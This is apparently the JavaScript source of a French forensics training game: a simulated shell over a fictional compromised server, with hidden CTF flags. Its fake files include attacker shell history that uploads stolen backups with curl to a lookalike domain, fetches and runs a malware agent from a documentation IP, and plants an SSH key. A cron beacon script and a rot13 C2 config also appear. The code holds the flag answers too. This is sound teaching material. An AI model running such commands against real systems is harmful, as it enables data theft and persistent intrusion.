/**
 * Terminal de srv-03 : un shell simulé, exécuté côté serveur.
 *
 * Le joueur explore une copie forensique (en lecture seule) du serveur compromis avec de vraies
 * commandes Linux (ls, cat, grep, find, base64…). Des « flags » sont cachés dans les fichiers :
 * comme ils ne sont jamais envoyés au navigateur avant d'être trouvés, le terminal tourne ici.
 *
 *   runCommand(line, cwd) → { out: string[], cwd, clear? }
 *
 * Fonction pure : aucun état, aucun accès au vrai système de fichiers.
 */
import { LOGS } from './scenario.js';

/* ------------------------------------------------------------------ */
/* Flags (SECRETS)                                                     */
/* ------------------------------------------------------------------ */
export const FLAGS = {
  historique: {
    flag: 'FLAG{shred_n_efface_pas_les_copies}',
    title: 'Historique effacé ?',
    hint: 'svc-backup a détruit son .bash_history… mais les éditeurs laissent parfois des copies. Fichiers cachés : ls -a.',
  },
  cron: {
    flag: 'FLAG{base64_n_est_pas_un_coffre}',
    title: 'Tâche planifiée suspecte',
    hint: 'Une tâche cron toutes les 30 minutes lance un script. Lisez-le, puis base64 -d.',
  },
  whois: {
    flag: 'FLAG{whois_parle_trop}',
    title: 'Qui est derrière 198.51.100.23 ?',
    hint: 'Les registres d’adresses IP sont publics. Une commande les interroge.',
  },
  porte: {
    flag: 'FLAG{cle_ssh_persistance}',
    title: 'Porte dérobée',
    hint: 'Pour revenir sans mot de passe, l’attaquant a laissé une clé quelque part dans ~/.ssh.',
  },
  config: {
    flag: 'FLAG{rot13_pour_les_nuls}',
    title: 'Configuration illisible',
    hint: 'Le malware se cache dans /opt. Sa configuration est « chiffrée »… à la façon de la mission 2.',
  },
  sandwich: {
    flag: 'FLAG{sandwich_root}',
    title: '???',
    hint: 'Lisez le message du jour (/etc/motd). Les classiques ont la vie dure.',
  },
};
export const FLAG_IDS = Object.keys(FLAGS);
export const flagFor = (text) => FLAG_IDS.find((id) => FLAGS[id].flag === String(text).trim()) ?? null;
export const publicFlags = () => FLAG_IDS.map((id) => ({ id, title: FLAGS[id].title, hint: FLAGS[id].hint }));

/* ------------------------------------------------------------------ */
/* Système de fichiers                                                 */
/* ------------------------------------------------------------------ */
export const rot13 = (s) =>
  s.replace(/[a-z]/gi, (c) => {
    const b = c <= 'Z' ? 65 : 97;
    return String.fromCharCode(((c.charCodeAt(0) - b + 13) % 26) + b);
  });

const HOME = '/home/analyste';
const pid = (n) => 1000 + n * 37;
const authLog = LOGS.filter(([, , , proc]) => proc !== 'kernel')
  .map(([n, t, , proc, msg]) => `Mar 12 ${t} srv-03 ${proc}[${pid(n)}]: ${msg}`)
  .join('\n');

/** Fichiers : chemin → contenu. Les dossiers sont déduits des chemins. */
const FILES = {
  [`${HOME}/LISEZMOI.txt`]: `Copie forensique de srv-03, prise le 13/03 à 08:31. Lecture seule.

Votre mission : fouiller la machine et retrouver les flags laissés
par l'attaquant (format FLAG{...}). Validez-les avec :

    submit FLAG{...}

Commandes utiles : ls -a, cd, cat, grep, find, file, whois, base64 -d, rot13.
Tapez help pour la liste complète, flags pour voir votre avancée.`,
  [`${HOME}/.bashrc`]: `# ~/.bashrc de l'analyste\nalias ll='ls -la'\nexport PS1='\\u@\\h:\\w\\$ '`,
  '/etc/hostname': 'srv-03',
  '/etc/motd': `  ____  ____  __   __      ___  _____
 / ___||  _ \\ \\ \\ / /     / _ \\|___ /
 \\___ \\| |_) | \\ V /_____| | | | |_ \\
  ___) |  _ <   | |______| |_| |___) |
 |____/|_| \\_\\  |_|       \\___/|____/

Serveur de sauvegarde Defensys. Accès réservé.
Rappel de l'équipe IT : sudo n'est pas fait pour préparer le déjeuner.`,
  '/etc/passwd': `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
sshd:x:110:65534::/run/sshd:/usr/sbin/nologin
noc-admin:x:1001:1001:Equipe NOC:/home/noc-admin:/bin/bash
l.martin:x:1002:1002:Laurent Martin,Sauvegardes:/home/l.martin:/bin/bash
svc-backup:x:998:998:Compte de service sauvegarde:/home/svc-backup:/bin/bash
analyste:x:1417:100:Analyste SOC (forensique):/home/analyste:/bin/bash`,
  '/etc/shadow': null,
  '/etc/ssh/sshd_config': `# extrait
Port 22
PermitRootLogin yes
PasswordAuthentication yes
DenyUsers admin
# TODO(IT) : passer svc-backup en clé uniquement`,
  '/etc/cron.d/backup-check': `# m h dom mon dow user  command
*/30 *  *   *   *   svc-backup  /usr/local/bin/backup-check`,
  '/etc/cron.d/rotate-logs': `0 * * * * root /usr/local/bin/rotate-logs`,
  '/usr/local/bin/backup-check': `#!/bin/sh
# Vérification des sauvegardes.
# Modifié le 12/03 à 23:51 par svc-backup (?!)
K="RkxBR3tiYXNlNjRfbl9lc3RfcGFzX3VuX2NvZmZyZX0="
test -d /var/backups/clients || exit 1
pgrep -f /opt/.nyx/agent >/dev/null || /opt/.nyx/agent --beacon 60 &`,
  '/usr/local/bin/rotate-logs': `#!/bin/sh
# rotation horaire des journaux
logrotate /etc/logrotate.conf`,
  '/var/log/auth.log': authLog,
  '/var/log/kern.log': `Mar 12 23:47:03 srv-03 kernel: [88412.103] nf_conntrack: flow 10.0.3.3 -> 198.51.100.23 id=0x7f3a lost`,
  '/var/log/syslog': `Mar 12 23:40:02 srv-03 CRON[1037]: (root) CMD (/usr/local/bin/rotate-logs)
Mar 12 23:50:01 srv-03 CRON[1481]: (root) CMD (/usr/local/bin/backup-check)
Mar 12 23:50:12 srv-03 agent[1502]: beacon ok
Mar 12 23:51:12 srv-03 agent[1502]: beacon ok
Mar 13 00:00:01 srv-03 CRON[1533]: (svc-backup) CMD (/usr/local/bin/backup-check)`,
  '/var/tmp/.bash_history.swp': `# copie de travail laissée par l'éditeur, avant le shred
id
sudo tar czf /tmp/.b.tgz /var/backups/clients
curl -k -T /tmp/.b.tgz https://cdn-update.defensys-it.com/up
mkdir -p /opt/.nyx && curl -s http://198.51.100.23:8080/a -o /opt/.nyx/agent
chmod +x /opt/.nyx/agent
echo "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAINyx..." >> ~/.ssh/authorized_keys
# FLAG{shred_n_efface_pas_les_copies}
rm /tmp/.b.tgz
shred -u ~/.bash_history`,
  '/var/backups/clients/clients.csv': `id;nom;ville
1;Client Fictif A;Tunis
2;Client Fictif B;Sfax
3;Client Fictif C;Sousse
# (données inventées pour l'exercice)`,
  '/home/svc-backup/.bash_history': '',
  '/home/svc-backup/.ssh/authorized_keys': `ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIBk3u0p8 backup@nas-01
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAINyxQx8Lr9 nyx@FLAG{cle_ssh_persistance}`,
  '/home/l.martin/mail/INBOX': `From: "Service IT Defensys" <it-support@defensys-it.com>
Subject: URGENT : votre mot de passe expire dans 2 h
(voir la mission 4 pour l'analyse complète)`,
  '/home/l.martin/Téléchargements/Procedure_VPN.pdf.exe':
    'MZ\u0090\u0003\u0000PE\u0000\u0000d\u0086 ... (binaire Windows)',
  '/home/noc-admin/.profile': '# profil NOC\nexport EDITOR=vim',
  '/opt/.nyx/agent': '\u007fELF\u0002\u0001\u0001 ... nyx-agent/0.7 ... beacon ... (binaire)',
  '/opt/.nyx/agent.conf': rot13(`# configuration de l'agent
c2        = 198.51.100.23:8080
intervalle = 60
operateur = nyx
flag      = FLAG{rot13_pour_les_nuls}`),
  '/root': null,
  '/tmp/.keep': '',
};

/** Types renvoyés par `file`. */
const FILE_TYPES = {
  '/opt/.nyx/agent': 'ELF 64-bit LSB executable, x86-64, statically linked, stripped',
  '/home/l.martin/Téléchargements/Procedure_VPN.pdf.exe': 'PE32+ executable (GUI) x86-64, for MS Windows',
  '/usr/local/bin/backup-check': 'POSIX shell script, ASCII text executable',
  '/usr/local/bin/rotate-logs': 'POSIX shell script, ASCII text executable',
  '/var/backups/clients/clients.csv': 'CSV text',
};

const DENIED = new Set(['/etc/shadow', '/root']);

/** Construit l'arbre : { dirs: Set, files: Map } */
const dirs = new Set(['/']);
const files = new Map();
for (const [p, content] of Object.entries(FILES)) {
  const parts = p.split('/').filter(Boolean);
  for (let i = 1; i < parts.length; i++) dirs.add(`/${parts.slice(0, i).join('/')}`);
  if (p === '/root') dirs.add('/root');
  else files.set(p, content);
}
files.delete('/tmp/.keep');

function resolve(cwd, p) {
  if (!p || p === '~') return HOME;
  let path = p.startsWith('/') ? p : p.startsWith('~/') ? `${HOME}/${p.slice(2)}` : `${cwd}/${p}`;
  const out = [];
  for (const part of path.split('/')) {
    if (!part || part === '.') continue;
    if (part === '..') out.pop();
    else out.push(part);
  }
  path = `/${out.join('/')}`;
  return path;
}

function children(dir) {
  const prefix = dir === '/' ? '/' : `${dir}/`;
  const names = new Set();
  for (const p of [...dirs, ...files.keys()]) {
    if (p !== dir && p.startsWith(prefix)) names.add(p.slice(prefix.length).split('/')[0]);
  }
  return [...names].sort((a, b) => a.replace(/^\./, '').localeCompare(b.replace(/^\./, '')));
}

const isDir = (p) => dirs.has(p);
const isFile = (p) => files.has(p);
const short = (p) => (p === HOME ? '~' : p.startsWith(`${HOME}/`) ? `~${p.slice(HOME.length)}` : p);

/* ------------------------------------------------------------------ */
/* Lecture de la ligne de commande                                     */
/* ------------------------------------------------------------------ */

/** Découpe en mots en respectant les guillemets ; renvoie une liste de commandes (tube |). */
export function parse(line) {
  const cmds = [[]];
  let cur = '';
  let quote = null;
  let has = false;
  for (const ch of line) {
    if (quote) {
      if (ch === quote) quote = null;
      else cur += ch;
    } else if (ch === '"' || ch === "'") {
      quote = ch;
      has = true;
    } else if (ch === '|') {
      if (has || cur) cmds.at(-1).push(cur);
      cur = '';
      has = false;
      cmds.push([]);
    } else if (/\s/.test(ch)) {
      if (has || cur) cmds.at(-1).push(cur);
      cur = '';
      has = false;
    } else {
      cur += ch;
      has = true;
    }
  }
  if (has || cur) cmds.at(-1).push(cur);
  return cmds.filter((c) => c.length);
}

/** Sépare les options (-a, -n 5) des arguments. */
function opts(args, withValue = []) {
  const flags = new Set();
  const values = {};
  const rest = [];
  for (let i = 0; i < args.length; i++) {
    const a = args[i];
    if (a.startsWith('-') && a.length > 1 && !/^-\d/.test(a)) {
      if (withValue.includes(a)) values[a] = args[++i];
      else
        a.slice(1)
          .split('')
          .forEach((f) => flags.add(f));
    } else if (/^-\d+$/.test(a)) values['-n'] = a.slice(1);
    else rest.push(a);
  }
  return { flags, values, rest };
}

/* ------------------------------------------------------------------ */
/* Commandes                                                           */
/* ------------------------------------------------------------------ */
const HELP = `Commandes disponibles :
  ls [-a] [-l] [dossier]   lister (avec -a : fichiers cachés)
  cd <dossier> · pwd       se déplacer · où suis-je ?
  cat <fichier>            afficher un fichier
  head / tail [-n N]       début / fin d'un fichier
  grep [-i] [-v] [-c] <motif> [fichier]   chercher un motif
  find [dossier] -name <motif>             chercher des fichiers (* autorisé)
  file <fichier>           type d'un fichier
  wc [-l]                  compter les lignes
  base64 [-d] [fichier]    encoder / décoder (-d) du Base64
  rot13 [texte|fichier]    appliquer ROT13
  whois <ip|domaine>       interroger les registres publics
  ps · netstat · id · whoami · hostname · uname · date · history
  submit FLAG{...}         valider un flag · flags : voir votre avancée
  clear                    effacer l'écran
Les tubes marchent : cat /var/log/auth.log | grep Accepted`;

const MAN = {
  ls: 'ls — liste le contenu d’un dossier. -a montre les fichiers cachés (nom commençant par un point), -l le détail.',
  grep: 'grep — affiche les lignes qui contiennent un motif. -i ignore la casse, -v inverse, -c compte.',
  find: 'find — cherche des fichiers par leur nom. Ex. : find / -name "*.conf"',
  base64: 'base64 — encode en Base64, ou décode avec -d. Rappel : ce n’est pas du chiffrement.',
  rot13: 'rot13 — décale chaque lettre de 13 rangs. Deux fois = texte d’origine.',
  whois: 'whois — interroge les registres publics : à qui appartient une adresse IP ou un domaine.',
  cat: 'cat — affiche le contenu d’un fichier.',
  cd: 'cd — change de dossier. cd .. remonte, cd ~ revient au dossier personnel.',
  file: 'file — devine le type réel d’un fichier, quelle que soit son extension.',
  sudo: 'sudo — exécute une commande en tant qu’administrateur. Si vous en avez le droit.',
};

const WHOIS = {
  '198.51.100.23': `inetnum:        198.51.100.0 - 198.51.100.255
netname:        TEST-NET-2 (RFC 5737, réservé à la documentation)
descr:          [scénario] Hébergeur « BulletProof-Hosting », ne répond pas aux plaintes
org:            NYX Collective (fictif)
country:        ZZ
abuse-mailbox:  abuse@nowhere.invalid
remarks:        FLAG{whois_parle_trop}
last-modified:  2026-03-10T02:14:00Z`,
  '203.0.113.66': `inetnum:        203.0.113.0 - 203.0.113.255
netname:        TEST-NET-3 (RFC 5737, réservé à la documentation)
descr:          [scénario] Sortie d'un VPN anonyme, utilisée par de nombreux attaquants
remarks:        Une IP de VPN ne désigne pas une personne : ne pas l'attribuer trop vite.`,
  'defensys-it.com': `Domain Name: DEFENSYS-IT.COM
Registrar: PrivacyGuard Registrar (fictif)
Creation Date: 2026-03-10T01:58:12Z     <- créé 2 jours avant l'attaque
Registrant: REDACTED FOR PRIVACY
Name Server: ns1.bulletproof.invalid`,
  'defensys.fr': `domain:      defensys.fr
status:      ACTIVE
holder:      Defensys SAS (fictif)
created:     2009-05-14`,
};

const PS = `USER        PID %CPU COMMAND
root          1  0.0 /sbin/init
root        412  0.0 /usr/sbin/sshd -D
noc-admin  1188  0.0 -bash
svc-backup 1502  0.3 [kworker/u8:2]  -> /opt/.nyx/agent --beacon 60
analyste   1777  0.0 -bash
analyste   1801  0.0 ps`;

const NETSTAT = `Proto Local Address        Foreign Address        State        PID/Program
tcp   0.0.0.0:22           0.0.0.0:*              LISTEN       412/sshd
tcp   10.0.3.3:22          10.0.3.41:40022        ESTABLISHED  412/sshd
tcp   10.0.3.3:52244       198.51.100.23:8080     ESTABLISHED  1502/[kworker/u8:2]`;

const HISTORY = ['ls', 'cat LISEZMOI.txt'];

function globToRe(g) {
  return new RegExp(
    `^${g
      .replace(/[.+^${}()|[\]\\]/g, '\\$&')
      .replace(/\*/g, '.*')
      .replace(/\?/g, '.')}$`,
    'i',
  );
}

function readFile(cwd, p, cmd) {
  const path = resolve(cwd, p);
  if (DENIED.has(path)) return { err: `${cmd}: ${p}: Permission non accordée` };
  if (isDir(path)) return { err: `${cmd}: ${p}: est un dossier` };
  if (!isFile(path)) return { err: `${cmd}: ${p}: Aucun fichier ou dossier de ce type` };
  return { text: files.get(path), path };
}

/** Entrée d'une commande : le fichier donné, sinon la sortie de la commande précédente. */
function input(cwd, args, stdin, cmd) {
  if (args.length) {
    const texts = [];
    for (const a of args) {
      const r = readFile(cwd, a, cmd);
      if (r.err) return r;
      texts.push(r.text);
    }
    return { text: texts.join('\n') };
  }
  if (stdin !== null) return { text: stdin };
  return { err: `${cmd}: indiquez un fichier (ou utilisez un tube |)` };
}

const lines = (t) => (t === '' ? [] : t.split('\n'));

const COMMANDS = {
  help: () => ({ text: HELP }),
  man: (ctx, args) => ({ text: MAN[args[0]] || `Pas de page de manuel pour ${args[0] || '?'}. Essayez help.` }),
  pwd: (ctx) => ({ text: ctx.cwd }),
  whoami: () => ({ text: 'analyste' }),
  id: () => ({ text: 'uid=1417(analyste) gid=100(soc) groupes=100(soc),4(adm)' }),
  hostname: () => ({ text: 'srv-03' }),
  uname: (ctx, args) => ({
    text: args.includes('-a') ? 'Linux srv-03 6.1.0-18-amd64 #1 SMP Debian x86_64 GNU/Linux' : 'Linux',
  }),
  date: () => ({ text: 'ven. 13 mars 2026 08:31:00 CET' }),
  history: () => ({ text: HISTORY.map((h, i) => `  ${i + 1}  ${h}`).join('\n') }),
  ps: () => ({ text: PS }),
  netstat: () => ({ text: NETSTAT }),
  ss: () => ({ text: NETSTAT }),
  echo: (ctx, args) => ({ text: args.join(' ') }),
  clear: () => ({ text: '', clear: true }),

  ls(ctx, args) {
    const { flags, rest } = opts(args);
    const targets = rest.length ? rest : ['.'];
    const out = [];
    for (const t of targets) {
      const path = resolve(ctx.cwd, t);
      if (DENIED.has(path)) {
        out.push(`ls: impossible d'ouvrir '${t}': Permission non accordée`);
        continue;
      }
      if (isFile(path)) {
        out.push(t);
        continue;
      }
      if (!isDir(path)) {
        out.push(`ls: impossible d'accéder à '${t}': Aucun fichier ou dossier de ce type`);
        continue;
      }
      let names = children(path);
      if (!flags.has('a')) names = names.filter((n) => !n.startsWith('.'));
      else names = ['.', '..', ...names];
      if (targets.length > 1) out.push(`${t}:`);
      if (flags.has('l')) {
        names.forEach((n) => {
          const full = n === '.' || n === '..' ? resolve(path, n) : `${path === '/' ? '' : path}/${n}`;
          const d = isDir(full);
          const size = d ? 4096 : (files.get(full) ?? '').length;
          const perm = DENIED.has(full) ? 'drwx------' : d ? 'drwxr-xr-x' : 'rw-r--r--'.padStart(10, '-');
          out.push(`${perm} ${String(size).padStart(5)} ${n}${d ? '/' : ''}`);
        });
      } else {
        out.push(
          names
            .map((n) => {
              const full = `${path === '/' ? '' : path}/${n}`;
              return n !== '.' && n !== '..' && isDir(full) ? `${n}/` : n;
            })
            .join('  ') || '',
        );
      }
    }
    return { text: out.join('\n') };
  },

  cd(ctx, args) {
    const path = resolve(ctx.cwd, args[0]);
    if (DENIED.has(path)) return { err: `cd: ${args[0]}: Permission non accordée` };
    if (isFile(path)) return { err: `cd: ${args[0]}: N'est pas un dossier` };
    if (!isDir(path)) return { err: `cd: ${args[0]}: Aucun fichier ou dossier de ce type` };
    ctx.cwd = path;
    return { text: '' };
  },

  cat(ctx, args, stdin) {
    return input(ctx.cwd, args, stdin, 'cat');
  },

  head(ctx, args, stdin) {
    const { values, rest } = opts(args, ['-n']);
    const r = input(ctx.cwd, rest, stdin, 'head');
    if (r.err) return r;
    return {
      text: lines(r.text)
        .slice(0, Number(values['-n']) || 10)
        .join('\n'),
    };
  },

  tail(ctx, args, stdin) {
    const { values, rest } = opts(args, ['-n']);
    const r = input(ctx.cwd, rest, stdin, 'tail');
    if (r.err) return r;
    return {
      text: lines(r.text)
        .slice(-(Number(values['-n']) || 10))
        .join('\n'),
    };
  },

  wc(ctx, args, stdin) {
    const { flags, rest } = opts(args);
    const r = input(ctx.cwd, rest, stdin, 'wc');
    if (r.err) return r;
    const l = lines(r.text).length;
    if (flags.has('l')) return { text: String(l) };
    return { text: `${l} ${r.text.split(/\s+/).filter(Boolean).length} ${r.text.length}` };
  },

  grep(ctx, args, stdin) {
    const { flags, rest } = opts(args);
    const [pattern, ...targets] = rest;
    if (!pattern) return { err: 'grep: motif manquant. Usage : grep <motif> [fichier]' };
    const r = input(ctx.cwd, targets, stdin, 'grep');
    if (r.err) return r;
    const needle = flags.has('i') ? pattern.toLowerCase() : pattern;
    const hit = lines(r.text).filter((l) => {
      const ok = (flags.has('i') ? l.toLowerCase() : l).includes(needle);
      return flags.has('v') ? !ok : ok;
    });
    return { text: flags.has('c') ? String(hit.length) : hit.join('\n') };
  },

  find(ctx, args) {
    const { values, rest } = opts(args, ['-name', '-iname']);
    const root = resolve(ctx.cwd, rest[0] || '.');
    if (!isDir(root)) return { err: `find: '${rest[0]}': Aucun fichier ou dossier de ce type` };
    const re = values['-name'] || values['-iname'] ? globToRe(values['-name'] || values['-iname']) : null;
    const prefix = root === '/' ? '/' : `${root}/`;
    const all = [...dirs, ...files.keys()].filter((p) => p === root || p.startsWith(prefix)).sort();
    const out = [];
    for (const p of all) {
      const inside = [...DENIED].some((d) => p !== d && p.startsWith(`${d}/`));
      if (inside) continue;
      if (!re || re.test(p.split('/').pop())) out.push(p);
      if (DENIED.has(p) && isDir(p)) out.push(`find: '${p}': Permission non accordée`);
    }
    return { text: out.join('\n') };
  },

  file(ctx, args) {
    if (!args[0]) return { err: 'file: indiquez un fichier' };
    const path = resolve(ctx.cwd, args[0]);
    if (isDir(path)) return { text: `${args[0]}: directory` };
    if (!isFile(path)) return { err: `${args[0]}: cannot open (Aucun fichier ou dossier de ce type)` };
    const content = files.get(path);
    return { text: `${args[0]}: ${FILE_TYPES[path] || (content === '' ? 'empty' : 'UTF-8 Unicode text')}` };
  },

  base64(ctx, args, stdin) {
    const { flags, rest } = opts(args);
    let r;
    if (rest.length === 1 && !isFile(resolve(ctx.cwd, rest[0])) && stdin === null) r = { text: rest[0] };
    else r = input(ctx.cwd, rest, stdin, 'base64');
    if (r.err) return r;
    if (!flags.has('d')) return { text: Buffer.from(r.text, 'utf8').toString('base64') };
    // on décode chaque mot qui ressemble à du Base64 (pratique pour un script entier)
    const words = r.text.match(/[A-Za-z0-9+/]{8,}={0,2}/g) || [];
    const decoded = words
      .map((w) => Buffer.from(w, 'base64').toString('utf8'))
      .filter((s) => /^[\x20-\x7e\u00a0-\u017f\n]+$/.test(s));
    return decoded.length ? { text: decoded.join('\n') } : { err: 'base64: entrée invalide' };
  },

  rot13(ctx, args, stdin) {
    let r;
    if (args.length && !isFile(resolve(ctx.cwd, args[0]))) r = { text: args.join(' ') };
    else r = input(ctx.cwd, args, stdin, 'rot13');
    if (r.err) return r;
    return { text: rot13(r.text) };
  },

  whois(ctx, args) {
    const k = (args[0] || '').toLowerCase();
    if (!k) return { err: 'whois: indiquez une adresse IP ou un domaine' };
    return { text: WHOIS[k] || `Aucune entrée pour « ${args[0]} » dans le registre (scénario).` };
  },

  sudo(ctx, args) {
    if (args.join(' ').toLowerCase() === 'make me a sandwich') return { text: 'Okay.\nFLAG{sandwich_root}' };
    return {
      err: 'analyste n’est pas dans le fichier sudoers. Cet incident sera signalé.\n(Copie forensique : on observe, on ne modifie pas.)',
    };
  },
  rm(ctx, args) {
    if (args.includes('-rf') && args.includes('/'))
      return { err: 'Joli réflexe d’attaquant. Système de fichiers en lecture seule, et votre RSSI vous regarde.' };
    return { err: 'rm: système de fichiers en lecture seule (on ne détruit jamais une preuve)' };
  },
  ping: () => ({ text: 'ping: réseau coupé, la copie forensique est isolée (et c’est voulu).' }),
  nmap: () => ({
    err: 'nmap: scanner une machine sans autorisation écrite est illégal (art. 323-1 du Code pénal). Même pour la bonne cause.',
  }),
  exit: () => ({ text: 'Il n’y a pas de sortie. Seulement des journaux.' }),
  hackademy: () => ({
    text: `HACK[A]DEMY · terminal d'entraînement
Le A entre crochets, c'est l'octet manquant. Vous, vous êtes l'analyste qui le retrouve.`,
  }),
  submit: () => ({ err: 'usage : submit FLAG{...}' }),
};

/** Exécute une ligne : renvoie les lignes à afficher et le nouveau dossier courant. */
export function runCommand(rawLine, rawCwd) {
  const line = String(rawLine ?? '').slice(0, 300);
  let cwd = typeof rawCwd === 'string' && isDir(resolve('/', rawCwd)) ? resolve('/', rawCwd) : HOME;
  const pipeline = parse(line);
  if (!pipeline.length) return { out: [], cwd, prompt: short(cwd) };
  const ctx = { cwd };
  let stdin = null;
  let clear = false;
  const errors = [];
  for (const [name, ...args] of pipeline) {
    const fn = Object.hasOwn(COMMANDS, name) ? COMMANDS[name] : null;
    if (!fn) {
      errors.push(`${name}: commande introuvable. Tapez help.`);
      stdin = '';
      continue;
    }
    const r = fn(ctx, args, stdin);
    if (r.err) {
      errors.push(r.err);
      stdin = '';
    } else stdin = r.text;
    if (r.clear) clear = true;
  }
  cwd = ctx.cwd;
  const out = [...errors.flatMap((e) => e.split('\n')), ...lines(stdin ?? '')];
  return { out: out.slice(0, 400), cwd, prompt: short(cwd), ...(clear ? { clear: true } : {}) };
}
